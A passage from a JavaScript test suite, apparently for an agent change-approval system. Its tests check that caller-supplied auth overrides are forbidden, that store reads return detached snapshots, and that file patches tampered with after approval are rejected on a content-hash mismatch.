        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\\nmodule.exports = { v: 2 };\\n" }],
        nowMs: FIXED_NOW + 550,
      });
      assert.equal(planned.adoption.workspaceRoot, workspaceRoot);
      const summary = ti.requestApproval(planned.adoption.adoptionId, { nowMs: FIXED_NOW + 600 });
      assert.throws(() => ti.approveChange(planned.adoption.adoptionId, {
        proposalId: cp.proposalId,
        version: 1,
        contentHash: summary.contentHash,
        note: 'attempt caller adapter override',
      }, {
        nowMs: FIXED_NOW + 700,
        operatorAuthAdapter: mockOperatorAdapter('operator', 'api', true),
      }), (error) => error.code === 'auth.forbidden');
      assert.equal(ti.getAdoptionPlan(planned.adoption.adoptionId).status, 'awaiting_approval');
    } finally {
      rmrf(dir);
    }
  }));

  results.push(await test('30. AdoptionStore reads are detached snapshots', async () => {
    const dir = mkTmp();
    try {
      const { ti } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'adoption-snapshot', 'agents/memory', ['agents/memory.js']);
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\\nmodule.exports = { v: 2 };\\n" }],
        nowMs: FIXED_NOW + 550,
      });
      const snapshot = ti.getAdoptionPlan(adoption.adoptionId);
      const originalContent = snapshot.filePatches[0].content;
      snapshot.filePatches[0].content = 'mutated outside store';
      snapshot.workspaceRoot = path.join(dir, 'attacker-workspace');

      const current = ti.getAdoptionPlan(adoption.adoptionId);
      assert.equal(current.filePatches[0].content, originalContent);
      assert.equal(current.workspaceRoot, path.resolve(path.join(dir, 'workspace')));
    } finally {
      rmrf(dir);
    }
  }));

  results.push(await test('31. Reject file-patch mutation after approval even when store digest is rewritten', async () => {
    const dir = mkTmp();
    try {
      const { ti, workspaceRoot } = makeEnv(dir);
      const { cp } = seedChangeProposal(ti, 'tampered-after-approval', 'agents/memory', ['agents/memory.js']);
      const { adoption } = ti.createAdoptionPlan(cp.proposalId, {
        filePatches: [{ path: 'agents/memory.js', content: "'use strict';\\nmodule.exports = { v: 2 };\\n" }],
        nowMs: FIXED_NOW + 550,
      });
      approveFlow(ti, adoption.adoptionId, cp);
      const record = ti.getAdoptionPlan(adoption.adoptionId);
      record.filePatches[0].content = "'use strict';\\nmodule.exports = { v: 999 };\\n";
      ti.adoptionStore.set(record);
      ti.adoptionStore.save();

      const target = path.join(workspaceRoot, 'agents', 'memory.js');
      const before = fs.readFileSync(target, 'utf8');
      assert.throws(() => ti.applyApprovedChange(adoption.adoptionId, {
        nowMs: FIXED_NOW + 800,
      }), (error) => error.code === 'auth.forbidden' &&
        error.details.policy.violations.some((item) => item.code === 'adoption_content_hash_mismatch'));
      assert.equal(fs.readFileSync(target, 'utf8'), before);
    } finally {
      rmrf(dir);
    }
  }));

  const failed = results.filter(r => !r.ok).length;
  console.log(`\nPhase 5.0-F Controlled Adoption Tests: ${results.length - failed}/${results.length} passed`);
  if (failed) process.exitCode = 1;
}

run();
